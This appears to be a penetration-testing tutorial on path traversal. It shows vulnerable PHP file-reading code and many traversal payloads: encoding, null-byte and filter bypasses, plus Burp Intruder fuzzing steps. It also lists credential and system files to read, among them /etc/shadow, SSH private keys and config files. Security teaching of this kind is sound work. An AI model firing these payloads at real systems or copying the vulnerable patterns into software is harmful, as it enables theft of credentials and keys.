# Path / Directory Traversal Vulnerabilities

## Introduction to Path Traversal Vulnerabilities & Basic Discovery

Path traversal (also called directory traversal) lets me read files outside the web root by manipulating file path parameters with `../` sequences.

If an app takes a filename from user input and reads it from disk:

```php
$file = $_GET['file'];
readfile('/var/www/html/documents/' . $file);
```

Normal: `?file=report.pdf` → reads `/var/www/html/documents/report.pdf`

Attack: `?file=../../../../etc/passwd` → reads `/etc/passwd`

### Finding traversal candidates

Look for parameters that reference files:

```
?file=report.pdf
?page=about.html
?template=default
?lang=en
?img=photo.jpg
?doc=invoice.pdf
?path=/uploads/file.txt
?load=config
```

### Basic test

```
?file=../../../etc/passwd
```

If `/etc/passwd` contents appear in the response — traversal confirmed.

---

## Bypassing Absolute Path Restriction

Some apps prepend an absolute path and strip leading slashes:

```php
$file = ltrim($_GET['file'], '/');
readfile('/var/www/html/docs/' . $file);
```

Stripping the leading `/` doesn't help if traversal uses `../`:

```
?file=../../../etc/passwd
```

The `ltrim` only strips leading slashes, not `../` sequences.

### When the app requires an absolute path

```
?file=/var/www/html/docs/../../../etc/passwd
```

Starting with the expected absolute path prefix, then traversing up.

---

## Bypassing Hard-coded Extensions

Some apps append a fixed extension:

```php
readfile('/var/www/docs/' . $_GET['file'] . '.pdf');
```

Normal: `?file=invoice` → reads `invoice.pdf`

### Null byte bypass (PHP < 5.3.4)

```
?file=../../../../etc/passwd%00
```

The null byte `%00` terminates the string in C-level file operations — the `.pdf` gets ignored.

### Path with extension override

```
?file=../../../../etc/passwd%00.jpg
?file=../../../../etc/passwd%00anything
```

---

## Bypassing Filtering

When `../` is stripped:

```php
$file = str_replace('../', '', $_GET['file']);
```

### Double encoding bypass

```
....//....//....//etc/passwd
```

After stripping `../`, `....//` becomes `../` — reconstructing the traversal.

```
..%2F..%2F..%2Fetc%2Fpasswd    # URL encoded /
..%252F..%252Fetc%252Fpasswd   # double URL encoded
..\/..\/..\/etc\/passwd         # backslash
```

### Non-recursive filter bypass

If the filter only strips `../` once:

```
....//....//....//etc/passwd
# After one pass of str_replace('../', ''):
../../../etc/passwd    ← still traversal
```

---

## Bypassing Hard-coded Paths

Some apps check that the path starts with an expected directory:

```php
if (strpos($file, '/var/www/html/uploads/') !== 0) {
    die('Access denied');
}
readfile($file);
```

```
?file=/var/www/html/uploads/../../../../../../etc/passwd
```

The string starts with the required prefix, then traverses out of it.

---

## Bypassing Advanced Filtering

### URL encoding variations

```
%2e%2e%2f         # ../
%2e%2e/           # ../
..%2f             # ../
%2e%2e%5c         # ..\  (Windows)
..%5c             # ..\
%252e%252e%252f   # double URL encode
```

### Unicode/overlong encoding (older systems)

```
..%c0%af          # overlong UTF-8 encoding of /
..%ef%bc%8f       # fullwidth solidus
```

### Path normalization tricks

```
/var/www/html/./../../etc/passwd
/var/www/html/uploads/../../../etc/passwd
```

---

## Bypassing Extreme Filtering

When almost all traversal patterns are detected, use Burp Intruder with a comprehensive payload list.

```
1. Identify the file parameter
2. Send request to Intruder
3. Mark the file parameter as injection point
4. Payload list: SecLists/Fuzzing/LFI/LFI-Jhaddix.txt
5. Run attack
6. Sort by response length — different length = file was read
```

SecLists traversal payloads:

```bash
ls /usr/share/seclists/Fuzzing/LFI/
# LFI-Jhaddix.txt — comprehensive list
# LFI-gracefulsecurity-windows.txt
# LFI-gracefulsecurity-linux.txt
```

### File targets beyond /etc/passwd

```
/etc/passwd              # user accounts (confirms traversal)
/etc/shadow              # hashed passwords (needs root)
/etc/hosts               # internal network hostnames
/proc/self/environ       # environment variables (may have secrets)
/proc/self/cmdline       # how the process was started
/var/log/apache2/access.log  # access logs (for log poisoning → RCE)
/home/user/.ssh/id_rsa   # SSH private key
/var/www/html/config.php # web app config (DB credentials)
C:\Windows\win.ini       # Windows version confirmation
C:\Windows\System32\drivers\etc\hosts
```

---

_@kayShahbaaz (kayn0x)_
